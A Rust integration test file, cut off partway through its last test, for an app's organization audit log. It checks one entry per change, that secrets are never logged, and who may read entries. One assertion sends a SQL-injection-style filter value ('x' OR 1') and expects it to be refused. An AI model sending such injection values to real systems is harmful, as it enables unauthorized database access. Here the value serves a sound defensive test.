//! Each organization's audit log (TEAM-63): every change to its people, settings, keys and
//! projects writes exactly one entry naming who did what to what, in the transaction of the change;
//! a key is named and never its value; the owners and the administrator of the instance read it,
//! members do not, and no organization reads another's; entries go a year after they were written.

mod common;

use std::sync::atomic::{AtomicU32, Ordering};
use std::sync::Arc;

use axum::http::{Method, StatusCode};
use chrono::{Duration, SecondsFormat, TimeZone, Utc};
use common::resend::Resend;
use common::{act_in, join_org, other_org, Client};
use hub_app::db::query_all;
use hub_app::services::audit::Target;
use hub_app::services::retention;
use hub_app::{Actor, ApiError, App, Config};
use hub_core::AuditKind;
use hub_server::{build_router, modules};
use serde_json::{json, Value};

static NEXT: AtomicU32 = AtomicU32::new(0);

/// Organization 1, owned by the instance's administrator (Bartek, signed in as `admin`), with
/// e-mail set up, and organization 2 ("Other company") owned by Olga.
struct Scene {
    app: App,
    admin: Client,
    admin_id: i64,
    olga: Client,
    olga_id: i64,
    resend: Arc<Resend>,
}

async fn scene() -> Scene {
    let directory = std::env::temp_dir().join(format!("team-hub-audit-{}-{}", std::process::id(), NEXT.fetch_add(1, Ordering::Relaxed)));
    let _ = std::fs::remove_dir_all(&directory);
    let (resend, url) = Resend::start();
    let config = Config { resend_url: url, base_url: "https://hub.example/".to_string(), ..Config::for_tests(directory) };
    let app = App::new(config, modules()).unwrap();
    let mut admin = Client::new(build_router(app.clone()));
    admin.setup(false).await;
    admin.put("/api/admin/mail", json!({ "apiKey": "re_secret_1234", "from": "TeamHub <hello@hub.dev>" })).await;
    let (olga, olga_id) = other_org(&app, &mut admin, "Olga Other", "olga@other.dev").await;
    let admin_id = id(&app, "SELECT id FROM user WHERE email = 'admin@example.com'");

    Scene { app, admin, admin_id, olga, olga_id, resend }
}

fn id(app: &App, sql: &str) -> i64 {
    app.read(|connection| Ok(connection.query_row(sql, [], |row| row.get(0))?)).unwrap()
}

/// The log of `org`, oldest first, every column of an entry.
fn log(app: &App, org: i64) -> Vec<Value> {
    app.read(|connection| {
        query_all(
            connection,
            "SELECT json_object('kind', kind, 'actorId', actor_id, 'actorName', actor_name, 'actorLabel', actor_label, 'targetType', target_type,
                    'targetId', target_id, 'target', target_label, 'project', project, 'detail', json(detail), 'at', at)
             FROM org_audit WHERE org_id = ?1 ORDER BY id",
            [org],
            |row| row.get::<_, String>(0),
        )
    })
    .unwrap()
    .into_iter()
    .map(|text| serde_json::from_str(&text).unwrap())
    .collect()
}

/// Every column of every entry of every organization, as text: what must never hold a secret.
fn everything(app: &App) -> String {
    app.read(|connection| {
        query_all(
            connection,
            "SELECT coalesce(actor_name, '') || '|' || coalesce(actor_label, '') || '|' || kind || '|' || target_type || '|' || target_label
                    || '|' || coalesce(project, '') || '|' || detail FROM org_audit",
            [],
            |row| row.get::<_, String>(0),
        )
    })
    .unwrap()
    .join("\n")
}

/// Runs `step`, then answers the one entry it added to the log of `org`; fails when it added
/// none, or more than one.
async fn one<F: std::future::Future<Output = ()>>(app: &App, org: i64, step: F) -> Value {
    let before = log(app, org).len();
    step.await;
    let after = log(app, org);
    assert_eq!(after.len(), before + 1, "exactly one entry: {:#?}", &after[before..]);

    after[before].clone()
}

/// Runs `step` and checks it added nothing to the log of `org`.
async fn none<F: std::future::Future<Output = ()>>(app: &App, org: i64, step: F) {
    let before = log(app, org).len();
    step.await;
    let after = log(app, org);
    assert_eq!(after.len(), before, "no entry: {:#?}", &after[before..]);
}

/// Marks the address of `user_id` as confirmed, as the link mailed to it would.
fn proven(app: &App, user_id: i64) {
    app.db.write(|tx| Ok(tx.execute("UPDATE user SET email_proven = 1 WHERE id = ?1", [user_id])?)).unwrap();
}

fn link_token(resend: &Resend) -> String {
    let text = resend.last()["text"].as_str().unwrap().to_string();

    text.split("https://hub.example/invite#").nth(1).unwrap().lines().next().unwrap().to_string()
}

#[tokio::test(flavor = "multi_thread")]
async fn each_change_to_the_people_writes_one_entry_naming_who_did_what_to_whom() {
    let Scene { app, mut admin, admin_id, mut olga, olga_id, resend } = scene().await;

    let renamed = one(&app, 1, async { admin.patch("/api/org", json!({ "name": "Acme" })).await; }).await;
    assert_eq!((renamed["kind"].clone(), renamed["actorId"].clone(), renamed["target"].clone()), (json!("org.renamed"), json!(admin_id), json!("Acme")));
    assert_eq!(renamed["detail"], json!({ "name": { "from": "team-hub", "to": "Acme" } }));
    none(&app, 1, async { admin.patch("/api/org", json!({ "name": "Acme" })).await; }).await;

    let mut kate_id = 0;
    let added = one(&app, 1, async {
        kate_id = admin.post("/api/users", json!({ "name": "Kate Member", "email": "kate@example.com", "password": "long enough" })).await["id"].as_i64().unwrap();
    })
    .await;
    assert_eq!((added["kind"].clone(), added["targetId"].clone(), added["target"].clone()), (json!("member.added"), json!(kate_id), json!("Kate Member")));
    assert_eq!(added["detail"], json!({ "role": "member" }));

    let kate = format!("/api/users/{kate_id}");
    let promoted = one(&app, 1, async { admin.patch(&kate, json!({ "orgRole": "owner" })).await; }).await;
    assert_eq!((promoted["kind"].clone(), promoted["detail"].clone()), (json!("member.role_changed"), json!({ "role": { "from": "member", "to": "owner" } })));
    // The form sends what it shows: the same role again is no change.
    none(&app, 1, async { admin.patch(&kate, json!({ "orgRole": "owner", "active": true })).await; }).await;
    assert_eq!(one(&app, 1, async { admin.patch(&kate, json!({ "active": false })).await; }).await["kind"], "member.deactivated");
    assert_eq!(one(&app, 1, async { admin.patch(&kate, json!({ "active": true })).await; }).await["kind"], "member.activated");
    let operator = one(&app, 1, async { admin.patch(&kate, json!({ "role": "admin" })).await; }).await;
    assert_eq!((operator["kind"].clone(), operator["detail"].clone()), (json!("member.instance_role_changed"), json!({ "role": { "from": "member", "to": "admin" } })));
    admin.patch(&kate, json!({ "role": "member" })).await;
    // Made one from the start: the entry says so, as the promotion did.
    let otto = one(&app, 1, async { admin.post("/api/users", json!({ "name": "Otto Operator", "email": "otto@example.com", "role": "admin" })).await; }).await;
    assert_eq!((otto["kind"].clone(), otto["detail"].clone()), (json!("member.added"), json!({ "role": "member", "instanceRole": "admin" })));

    // An invitation is named as the owner typed it.
    let sent = one(&app, 1, async { admin.post("/api/invitations", json!({ "name": "Ivy Invited", "email": "ivy@ivy.dev" })).await; }).await;
    assert_eq!((sent["kind"].clone(), sent["target"].clone(), sent["targetId"].clone()), (json!("invitation.sent"), json!("Ivy Invited <ivy@ivy.dev>"), Value::Null));
    let withdrawn = one(&app, 1, async { admin.delete("/api/invitations/pending/ivy@ivy.dev").await; }).await;
    assert_eq!((withdrawn["kind"].clone(), withdrawn["target"].clone()), (json!("invitation.withdrawn"), json!("Ivy Invited <ivy@ivy.dev>")));
    admin.post("/api/invitations", json!({ "name": "Ivy Invited", "email": "ivy@ivy.dev" })).await;
    let token = link_token(&resend);
    let mut ivy = Client::new(admin.router.clone());
    let mut ivy_id = 0;
    let accepted = one(&app, 1, async {
        ivy_id = ivy.post("/api/invitations/accept", json!({ "token": token, "password": "long enough" })).await["user"]["id"].as_i64().unwrap();
    })
    .await;
    assert_eq!((accepted["kind"].clone(), accepted["actorId"].clone(), accepted["targetId"].clone()), (json!("invitation.accepted"), json!(ivy_id), json!(ivy_id)));
    assert!(!everything(&app).contains(&token), "the link is never written down");

    // A new join code: that it changed, never the code.
    let mut code = String::new();
    let renewed = one(&app, 1, async { code = admin.post("/api/org/join-code", json!({})).await["code"].as_str().unwrap().to_string(); }).await;
    assert_eq!(renewed["kind"], "join_code.renewed");
    assert!(!everything(&app).contains(&code));

    // Approving a request adds a member: one entry, that the request was approved. Asking takes
    // a confirmed address while mail goes out (TEAM-64).
    proven(&app, olga_id);
    olga.post("/api/org/join", json!({ "code": code })).await;
    let request = admin.get("/api/org/join-requests").await[0]["id"].as_i64().unwrap();
    let approved = one(&app, 1, async { admin.post(&format!("/api/org/join-requests/{request}/approve"), json!({})).await; }).await;
    assert_eq!((approved["kind"].clone(), approved["targetId"].clone(), approved["target"].clone()), (json!("join_request.approved"), json!(olga_id), json!("Olga Other")));

    let removed = one(&app, 1, async { admin.delete(&format!("/api/users/{kate_id}/membership")).await; }).await;
    assert_eq!((removed["kind"].clone(), removed["actorId"].clone(), removed["targetId"].clone()), (json!("member.removed"), json!(admin_id), json!(kate_id)));
    join_org(&app, 2, ivy_id);
    let left = one(&app, 1, async { ivy.post("/api/org/leave", json!({})).await; }).await;
    assert_eq!((left["kind"].clone(), left["actorId"].clone(), left["targetId"].clone()), (json!("member.left"), json!(ivy_id), json!(ivy_id)));

    // Turned down from the profile: named as the owner typed it, and by no account, which the
    // invitation never told the organization.
    admin.post("/api/invitations", json!({ "name": "Ivy Again", "email": "ivy@ivy.dev" })).await;
    let mut ivy = Client::new(admin.router.clone());
    ivy.post("/api/login", json!({ "email": "ivy@ivy.dev", "password": "long enough" })).await;
    let declined = one(&app, 1, async { ivy.delete("/api/me/invitations/1").await; }).await;
    assert_eq!(
        (declined["kind"].clone(), declined["actorId"].clone(), declined["actorName"].clone(), declined["actorLabel"].clone(), declined["target"].clone()),
        (json!("invitation.declined"), Value::Null, Value::Null, json!("invited"), json!("Ivy Again <ivy@ivy.dev>"))
    );

    // Declining a request names whoever asked, whom its owners see in the request already.
    proven(&app, ivy_id);
    ivy.post("/api/org/join", json!({ "code": code })).await;
    let request = admin.get("/api/org/join-requests").await[0]["id"].as_i64().unwrap();
    let rejected = one(&app, 1, async { admin.post(&format!("/api/org/join-requests/{request}/reject"), json!({})).await; }).await;
    assert_eq!((rejected["kind"].clone(), rejected["targetId"].clone(), rejected["target"].clone()), (json!("join_request.rejected"), json!(ivy_id), json!("Ivy Invited")));

    // One of the people who cannot sign in yet is invited, and the invitation withdrawn: named by
    // their name, as the organization knows them.
    let paul_id = admin.post("/api/users", json!({ "name": "Paul Blank", "email": "paul@paul.dev" })).await["id"].as_i64().unwrap();
    let invitation = format!("/api/users/{paul_id}/invitation");
    let sent = one(&app, 1, async { admin.post(&invitation, json!({ "email": "paul@paul.dev", "language": "en" })).await; }).await;
    assert_eq!((sent["kind"].clone(), sent["target"].clone()), (json!("invitation.sent"), json!("Paul Blank <paul@paul.dev>")));
    let withdrawn = one(&app, 1, async { admin.delete(&invitation).await; }).await;
    assert_eq!((withdrawn["kind"].clone(), withdrawn["target"].clone()), (json!("invitation.withdrawn"), json!("Paul Blank <paul@paul.dev>")));
    none(&app, 1, async { admin.delete(&invitation).await; }).await;

    // An API token is named, never shown, in the organization it acts in.
    let mut secret = String::new();
    let created = one(&app, 1, async { secret = admin.post("/api/me/tokens", json!({ "name": "deploy" })).await["token"].as_str().unwrap().to_string(); }).await;
    assert_eq!((created["kind"].clone(), created["target"].clone()), (json!("api_token.created"), json!("deploy")));
    let token_id = admin.get("/api/me/tokens").await[0]["id"].as_i64().unwrap();
    assert_eq!(one(&app, 1, async { admin.delete(&format!("/api/me/tokens/{token_id}")).await; }).await["kind"], "api_token.revoked");
    assert!(!everything(&app).contains(&secret));

    // Nothing of this is organization 2's.
    assert!(log(&app, 2).is_empty(), "{:#?}", log(&app, 2));
}

#[tokio::test(flavor = "multi_thread")]
async fn settings_and_keys_are_recorded_by_name_and_never_a_value() {
    let Scene { app, mut admin, .. } = scene().await;

    let set = one(&app, 1, async { admin.put("/api/m/agents/settings", json!({ "apiKey": "sk-ant-first-secret-value" })).await; }).await;
    assert_eq!((set["kind"].clone(), set["targetType"].clone(), set["target"].clone()), (json!("secret.set"), json!("secret"), json!("agents.api_key")));
    assert_eq!(set["detail"], json!({}));
    assert_eq!(one(&app, 1, async { admin.put("/api/m/agents/settings", json!({ "apiKey": "sk-ant-second-secret-value" })).await; }).await["kind"], "secret.rotated");
    let capped = one(&app, 1, async { admin.put("/api/m/agents/settings", json!({ "monthlyCapUsd": 25.0 })).await; }).await;
    assert_eq!((capped["kind"].clone(), capped["target"].clone()), (json!("settings.changed"), json!("agents")));
    assert_eq!(capped["detail"], json!({ "changes": { "agents:monthly_cap_usd": { "from": null, "to": 25.0 } } }));
    assert_eq!(one(&app, 1, async { admin.put("/api/m/agents/settings", json!({ "clearApiKey": true })).await; }).await["kind"], "secret.removed");
    none(&app, 1, async { admin.put("/api/m/agents/settings", json!({ "monthlyCapUsd": 25.0 })).await; }).await;

    // A save that changes settings and sets a key says both, once each.
    let before = log(&app, 1).len();
    admin.put("/api/m/jira/settings", json!({ "baseUrl": "https://acme.atlassian.net", "email": "bot@acme.dev", "token": "jira-secret-token-value" })).await;
    let saved: Vec<Value> = log(&app, 1).split_off(before);
    assert_eq!(saved.iter().map(|entry| entry["kind"].as_str().unwrap()).collect::<Vec<_>>(), ["settings.changed", "secret.set"]);
    assert_eq!(saved[0]["detail"]["changes"]["jira:base_url"], json!({ "from": null, "to": "https://acme.atlassian.net" }));
    assert_eq!(saved[1]["target"], "jira.token");
    none(&app, 1, async { admin.put("/api/m/jira/settings", json!({ "baseUrl": "https://acme.atlassian.net", "email": "bot@acme.dev" })).await; }).await;
    let before = log(&app, 1).len();
    admin.put("/api/m/confluence/settings", json!({ "baseUrl": "https://acme.atlassian.net/wiki", "email": "bot@acme.dev", "token": "confluence-secret-token-value" })).await;
    let saved: Vec<Value> = log(&app, 1).split_off(before);
    assert_eq!(saved.iter().map(|entry| (entry["kind"].as_str().unwrap(), entry["target"].as_str().unwrap())).collect::<Vec<_>>(), [
        ("settings.changed", "confluence"),
        ("secret.set", "confluence.token")
    ]);
    assert_eq!(one(&app, 1, async { admin.put("/api/m/confluence/settings", json!({ "baseUrl": "https://acme.atlassian.net/wiki", "email": "bot@acme.dev", "clearToken": true })).await; }).await["kind"], "secret.removed");

    let schedule = json!({ "morning": "08:30", "afternoon": "15:00", "timezone": "Europe/Warsaw", "weekdaysOnly": true });
    let changed = one(&app, 1, async { admin.put("/api/admin/schedule", schedule.clone()).await; }).await;
    assert_eq!((changed["kind"].clone(), changed["target"].clone()), (json!("settings.changed"), json!("schedule")));
    none(&app, 1, async { admin.put("/api/admin/schedule", schedule.clone()).await; }).await;

    let text = everything(&app);
    for secret in ["first-secret", "second-secret", "jira-secret", "confluence-secret", "alue"] {
        assert!(!text.contains(secret), "{secret} is in the log: {text}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn the_admin_actions_of_a_project_are_in_its_organizations_log() {
    let Scene { app, mut admin, .. } = scene().await;
    let (_, kate_id) = admin.member("Kate Member", "kate@example.com").await;

    let created = one(&app, 1, async { admin.post("/api/projects", json!({ "key": "WEB", "name": "Web shop" })).await; }).await;
    assert_eq!((created["kind"].clone(), created["target"].clone(), created["project"].clone()), (json!("project.created"), json!("WEB"), json!("WEB")));
    let updated = one(&app, 1, async { admin.patch("/api/projects/WEB", json!({ "name": "Web store", "archived": false, "description": "Our shop" })).await; }).await;
    assert_eq!(updated["kind"], "project.updated");
    assert_eq!(
        updated["detail"],
        json!({ "changes": { "description": { "from": "", "to": "Our shop" }, "name": { "from": "Web shop", "to": "Web store" } } }),
        "only what changed"
    );
    none(&app, 1, async { admin.patch("/api/projects/WEB", json!({ "name": "Web store" })).await; }).await;

    let status_id = |project: &Value, name: &str| project["statuses"].as_array().unwrap().iter().find(|status| status["name"] == name).unwrap()["id"].as_i64().unwrap();
    let mut qa = 0;
    let added = one(&app, 1, async { qa = status_id(&admin.post("/api/projects/WEB/statuses", json!({ "name": "QA" })).await, "QA"); }).await;
    assert_eq!((added["kind"].clone(), added["target"].clone(), added["project"].clone()), (json!("project.status_added"), json!("QA"), json!("WEB")));
    let renamed = one(&app, 1, async { admin.patch(&format!("/api/projects/WEB/statuses/{qa}"), json!({ "name": "Review" })).await; }).await;
    assert_eq!(renamed["detail"], json!({ "changes": { "name": { "from": "QA", "to": "Review" } } }));
    none(&app, 1, async { admin.patch(&format!("/api/projects/WEB/statuses/{qa}"), json!({ "name": "Review" })).await; }).await;

    // A refused change leaves no entry: its issues need somewhere to go.
    admin.post("/api/issues", json!({ "projectKey": "WEB", "summary": "Checkout fails" })).await;
    assert_eq!(admin.patch("/api/issues/WEB-1", json!({ "statusId": qa })).await["statusId"], qa);
    none(&app, 1, async { assert_eq!(admin.refused(Method::DELETE, &format!("/api/projects/WEB/statuses/{qa}"), None).await, StatusCode::CONFLICT); }).await;
    let first = admin.get("/api/projects/WEB").await["statuses"][0]["id"].as_i64().unwrap();
    let deleted = one(&app, 1, async { admin.delete(&format!("/api/projects/WEB/statuses/{qa}?moveTo={first}")).await; }).await;
    assert_eq!((deleted["kind"].clone(), deleted["target"].clone()), (json!("project.status_deleted"), json!("Review")));

    let type_id = |project: &Value| project["types"].as_array().unwrap().iter().find(|kind| kind["name"] == "Spike").unwrap()["id"].as_i64().unwrap();
    let mut spike = 0;
    assert_eq!(one(&app, 1, async { spike = type_id(&admin.post("/api/projects/WEB/types", json!({ "name": "Spike" })).await); }).await["kind"], "project.type_added");
    assert_eq!(one(&app, 1, async { admin.patch(&format!("/api/projects/WEB/types/{spike}"), json!({ "icon": "bug" })).await; }).await["kind"], "project.type_changed");
    none(&app, 1, async { admin.patch(&format!("/api/projects/WEB/types/{spike}"), json!({ "icon": "bug" })).await; }).await;
    assert_eq!(one(&app, 1, async { admin.delete(&format!("/api/projects/WEB/types/{spike}")).await; }).await["kind"], "project.type_deleted");

    let mut api = 0;
    assert_eq!(
        one(&app, 1, async { api = admin.post("/api/projects/WEB/components", json!({ "name": "API" })).await["components"][0]["id"].as_i64().unwrap(); }).await["kind"],
        "project.component_added"
    );
    assert_eq!(
        one(&app, 1, async { admin.patch(&format!("/api/projects/WEB/components/{api}"), json!({ "description": "The REST API" })).await; }).await["kind"],
        "project.component_changed"
    );
    none(&app, 1, async { admin.patch(&format!("/api/projects/WEB/components/{api}"), json!({ "description": "The REST API" })).await; }).await;
    assert_eq!(one(&app, 1, async { admin.delete(&format!("/api/projects/WEB/components/{api}")).await; }).await["kind"], "project.component_deleted");

    let member = format!("/api/projects/WEB/members/{kate_id}");
    let set = one(&app, 1, async { admin.put(&member, json!({ "role": "viewer" })).await; }).await;
    assert_eq!((set["kind"].clone(), set["targetId"].clone(), set["detail"].clone()), (json!("project.member_set"), json!(kate_id), json!({ "role": { "from": null, "to": "viewer" } })));
    none(&app, 1, async { admin.put(&member, json!({ "role": "viewer" })).await; }).await;
    assert_eq!(one(&app, 1, async { admin.put(&member, json!({ "role": null })).await; }).await["kind"], "project.member_removed");

    let transitions = json!([{ "fromStatusId": null, "toStatusId": first, "name": "Reopen" }]);
    assert_eq!(one(&app, 1, async { admin.put("/api/projects/WEB/transitions", transitions.clone()).await; }).await["kind"], "project.transitions_changed");
    none(&app, 1, async { admin.put("/api/projects/WEB/transitions", transitions.clone()).await; }).await;

    let switched = one(&app, 1, async { admin.put("/api/projects/WEB/modules/wiki", json!({ "enabled": false })).await; }).await;
    assert_eq!((switched["kind"].clone(), switched["target"].clone(), switched["detail"].clone()), (json!("project.module_switched"), json!("wiki"), json!({ "enabled": false })));
    none(&app, 1, async { admin.put("/api/projects/WEB/modules/wiki", json!({ "enabled": false })).await; }).await;

    // The log outlives the project.
    let gone = one(&app, 1, async { admin.delete("/api/projects/WEB?confirm=WEB").await; }).await;
    assert_eq!((gone["kind"].clone(), gone["target"].clone(), gone["detail"].clone()), (json!("project.deleted"), json!("WEB"), json!({ "name": "Web store" })));
    assert!(log(&app, 1).iter().filter(|entry| entry["project"] == "WEB").count() > 15);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_module_switched_for_the_instance_is_in_every_organizations_log() {
    let Scene { app, mut admin, admin_id, .. } = scene().await;

    let before = (log(&app, 1).len(), log(&app, 2).len());
    admin.put("/api/admin/modules/timeline", json!({ "enabled": false })).await;
    let (first, second) = (log(&app, 1).split_off(before.0), log(&app, 2).split_off(before.1));
    assert_eq!(first.len(), 1);
    assert_eq!((first[0]["kind"].clone(), first[0]["actorId"].clone(), first[0]["target"].clone()), (json!("module.switched"), json!(admin_id), json!("timeline")));
    // Organization 2 learns that the instance's administrator did it, not which account.
    assert_eq!(second.len(), 1);
    assert_eq!((second[0]["actorId"].clone(), second[0]["actorName"].clone(), second[0]["actorLabel"].clone()), (Value::Null, Value::Null, json!("instance")));
    assert_eq!(second[0]["detail"], json!({ "enabled": false }));

    none(&app, 2, async { admin.put("/api/admin/modules/timeline", json!({ "enabled": false })).await; }).await;
    admin.put("/api/admin/modules/timeline", json!({ "enabled": true })).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn owners_and_the_instances_administrator_read_the_log_members_and_other_organizations_do_not() {
    let Scene { app, mut admin, admin_id, mut olga, olga_id, .. } = scene().await;
    let (mut mia, mia_id) = admin.member("Mia Member", "mia@example.com").await;
    admin.patch("/api/org", json!({ "name": "Acme" })).await;
    olga.patch("/api/org", json!({ "name": "Other Ltd" })).await;

    assert_eq!(mia.refused(Method::GET, "/api/org/audit", None).await, StatusCode::FORBIDDEN);

    let page = admin.get("/api/org/audit").await;
    let kinds: Vec<&str> = page["entries"].as_array().unwrap().iter().map(|entry| entry["kind"].as_str().unwrap()).collect();
    // Olga was added here before she moved to her own organization.
    assert_eq!(kinds, ["org.renamed", "member.added", "member.added"], "newest first");
    assert_eq!((page["entries"][1]["targetId"].clone(), page["entries"][2]["targetId"].clone()), (json!(mia_id), json!(olga_id)));
    assert_eq!(page["nextBefore"], Value::Null);

    // Olga's organization has its own, and an id of organization 1's only says where to start.
    let theirs = olga.get("/api/org/audit").await;
    assert_eq!(theirs["entries"].as_array().unwrap().len(), 1);
    assert_eq!((theirs["entries"][0]["actorId"].clone(), theirs["entries"][0]["targetLabel"].clone()), (json!(olga_id), json!("Other Ltd")));
    let past_ours = olga.get("/api/org/audit?before=999999").await;
    assert_eq!(past_ours["entries"], theirs["entries"]);
    let filtered = olga.get(&format!("/api/org/audit?actor={admin_id}")).await;
    assert_eq!(filtered["entries"], json!([]), "nobody of organization 1 is found in organization 2's log");

    // The instance's administrator reads the log of an organization they act in without owning it.
    join_org(&app, 2, admin_id);
    let mut operator = Client::new(admin.router.clone());
    operator.post("/api/login", json!({ "email": "admin@example.com", "password": "correct horse" })).await;
    act_in(&app, admin_id, 2);
    assert_eq!(operator.get("/api/org/audit").await["entries"], theirs["entries"]);

    // Paging, and narrowing by kind and by person.
    let mut ids = Vec::new();
    let mut before = None::<i64>;
    loop {
        let path = match before {
            Some(id) => format!("/api/org/audit?limit=1&before={id}"),
            None => "/api/org/audit?limit=1".to_string(),
        };
        let page = admin.get(&path).await;
        ids.extend(page["entries"].as_array().unwrap().iter().map(|entry| entry["id"].as_i64().unwrap()));
        match page["nextBefore"].as_i64() {
            Some(next) => before = Some(next),
            None => break,
        }
    }
    assert_eq!(ids.len(), 3);
    assert!(ids[0] > ids[1] && ids[1] > ids[2]);
    // A last page that is exactly full says there is no more.
    let full = admin.get("/api/org/audit?limit=3").await;
    assert_eq!((full["entries"].as_array().unwrap().len(), full["nextBefore"].clone()), (3, Value::Null));
    assert_eq!(admin.get("/api/org/audit?limit=2").await["nextBefore"], json!(ids[1]));
    assert_eq!(admin.get("/api/org/audit?kind=member").await["entries"].as_array().unwrap().len(), 2);
    assert_eq!(admin.get("/api/org/audit?kind=member.added").await["entries"].as_array().unwrap().len(), 2);
    assert_eq!(admin.get("/api/org/audit?kind=org").await["entries"].as_array().unwrap().len(), 1);
    assert_eq!(admin.get("/api/org/audit?kind=mem").await["entries"], json!([]), "a group is a whole part before the dot");
    assert_eq!(admin.get(&format!("/api/org/audit?actor={mia_id}")).await["entries"], json!([]));
    assert_eq!(admin.refused(Method::GET, "/api/org/audit?kind=x%27%20OR%201", None).await, StatusCode::BAD_REQUEST);

    // Narrowed to a person, the log holds exactly what they did.
    mia.post("/api/me/tokens", json!({ "name": "mine" })).await;
    let hers = admin.get(&format!("/api/org/audit?actor={mia_id}")).await["entries"].clone();
    assert_eq!(hers.as_array().unwrap().iter().map(|entry| (entry["kind"].clone(), entry["actorId"].clone())).collect::<Vec<_>>(), [(json!("api_token.created"), json!(mia_id))]);
    let his = admin.get(&format!("/api/org/audit?actor={admin_id}")).await["entries"].clone();
    assert_eq!(his.as_array().unwrap().iter().map(|entry| entry["id"].as_i64().unwrap()).collect::<Vec<_>>(), ids, "everything but Mia's");

    // An entry names its actor as they were when they acted.
    app.db.write(|tx| Ok(tx.execute("UPDATE user SET name = 'Bartek Renamed' WHERE id = ?1", [admin_id])?)).unwrap();
    assert_eq!(admin.get("/api/org/audit?kind=org").await["entries"][0]["actorName"], "Bartek Admin");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_tokens_revocation_is_in_the_log_of_the_organization_it_acted_in() {
    let Scene { app, mut admin, admin_id, .. } = scene().await;
    join_org(&app, 2, admin_id);
    let mut in_second = Client::new(admin.router.clone());
    in_second.post("/api/login", json!({ "email": "admin@example.com", "password": "correct horse" })).await;
    act_in(&app, admin_id, 2);

    let created = one(&app, 2, async { in_second.post("/api/me/tokens", json!({ "name": "theirs" })).await; }).await;
    assert_eq!((created["kind"].clone(), created["target"].clone()), (json!("api_token.created"), json!("theirs")));
    let token_id = id(&app, "SELECT id FROM api_token WHERE name = 'theirs'");

    // Revoked while acting in organization 1, it is organization 2's to read.
    let revoked = one(&app, 2, none(&app, 1, async { admin.delete(&format!("/api/me/tokens/{token_id}")).await; })).await;
    assert_eq!((revoked["kind"].clone(), revoked["targetId"].clone(), revoked["actorId"].clone()), (json!("api_token.revoked"), json!(token_id), json!(admin_id)));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_password_set_through_a_link_revokes_each_token_in_the_log_of_its_organization() {
    let Scene { app, mut admin, resend, .. } = scene().await;
    let (mut kate, kate_id) = admin.member("Kate Member", "kate@kate.dev").await;
    join_org(&app, 2, kate_id);
    kate.post("/api/me/tokens", json!({ "name": "here" })).await;
    let mut kate_in_second = Client::new(admin.router.clone());
    kate_in_second.post("/api/login", json!({ "email": "kate@kate.dev", "password": "long enough" })).await;
    act_in(&app, kate_id, 2);
    kate_in_second.post("/api/me/tokens", json!({ "name": "there" })).await;

    admin.post(&format!("/api/users/{kate_id}/password-link"), json!({ "language": "en" })).await;
    let token = link_token(&resend);
    let mut guest = Client::new(admin.router.clone());
    let mut there = Value::Null;
    let here = one(&app, 1, async {
        there = one(&app, 2, async { guest.post("/api/invitations/accept", json!({ "token": token, "password": "a new password" })).await; }).await;
    })
    .await;

    for (entry, name) in [(&here, "here"), (&there, "there")] {
        assert_eq!(
            (entry["kind"].clone(), entry["target"].clone(), entry["actorId"].clone(), entry["detail"].clone()),
            (json!("api_token.revoked"), json!(name), json!(kate_id), json!({ "reason": "password_set" }))
        );
    }
    assert_eq!(id(&app, "SELECT count(*) FROM api_token"), 0);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_password_set_through_a_link_revokes_the_runner_credentials_they_made() {
    let Scene { app, mut admin, resend, .. } = scene().await;
    let (mut kate, kate_id) = admin.member("Kate Member", "kate@kate.dev").await;
    admin.patch(&format!("/api/users/{kate_id}"), json!({ "orgRole": "owner" })).await;
    let created = one(&app, 1, async { kate.post("/api/runner-credentials", json!({ "name": "hers" })).await; }).await;
    admin.post("/api/runner-credentials", json!({ "name": "the administrator's" })).await;

    admin.post(&format!("/api/users/{kate_id}/password-link"), json!({ "language": "en" })).await;
    let token = link_token(&resend);
    let mut guest = Client::new(admin.router.clone());
    let revoked = one(&app, 1, async { guest.post("/api/invitations/accept", json!({ "token": token, "password": "a new password" })).await; }).await;

    assert_eq!(
        (revoked["kind"].clone(), revoked["target"].clone(), revoked["targetId"].clone(), revoked["actorId"].clone(), revoked["detail"].clone()),
        (json!("runner_credential.revoked"), json!("hers"), created["targetId"].clone(), json!(kate_id), json!({ "reason": "password_set" }))
    );
    assert_eq!(id(&app, "SELECT count(*) FROM runner_credential"), 1, "the administrator's stays");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_link_to_set_a_new_password_an_owner_sends_or_withdraws_is_in_the_log() {
    let Scene { app, mut admin, admin_id, resend, .. } = scene().await;
    let (_, kate_id) = admin.member("Kate Member", "kate@kate.dev").await;

    let sent = one(&app, 1, async { admin.post(&format!("/api/users/{kate_id}/password-link"), json!({ "language": "en" })).await; }).await;
    assert_eq!(
        (sent["kind"].clone(), sent["actorId"].clone(), sent["targetType"].clone(), sent["targetId"].clone(), sent["target"].clone(), sent["detail"].clone()),
        (json!("member.password_link_sent"), json!(admin_id), json!("user"), json!(kate_id), json!("Kate Member"), json!({}))
    );
    assert!(!everything(&app).contains(&link_token(&resend)), "the link is never written down");

    // Withdrawn where an invitation is: the link, which is all there is to withdraw.
    let withdrawal = format!("/api/users/{kate_id}/invitation");
    let withdrawn = one(&app, 1, async { admin.delete(&withdrawal).await; }).await;
    assert_eq!(
        (withdrawn["kind"].clone(), withdrawn["actorId"].clone(), withdrawn["targetId"].clone()),
        (json!("member.password_link_withdrawn"), json!(admin_id), json!(kate_id))
    );
    none(&app, 1, async { admin.delete(&withdrawal).await; }).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn what_the_owner_of_another_organization_changes_is_in_that_organizations_log_alone() {
    let Scene { app, mut admin, mut olga, olga_id, .. } = scene().await;
    // Organization 1 has the same cap, schedule and key already: compared with what organization 1
    // keeps, Olga's saves would change nothing, or rotate a key she never had.
    let schedule = json!({ "morning": "08:30", "afternoon": "15:00", "timezone": "Europe/Warsaw", "weekdaysOnly": true });
    admin.put("/api/m/agents/settings", json!({ "apiKey": "sk-ant-first-secret-value", "monthlyCapUsd": 25.0 })).await;
    admin.put("/api/admin/schedule", schedule.clone()).await;

    let set = one(&app, 2, none(&app, 1, async { olga.put("/api/m/agents/settings", json!({ "apiKey": "sk-ant-other-secret-value" })).await; })).await;
    assert_eq!((set["kind"].clone(), set["actorId"].clone(), set["target"].clone()), (json!("secret.set"), json!(olga_id), json!("agents.api_key")));
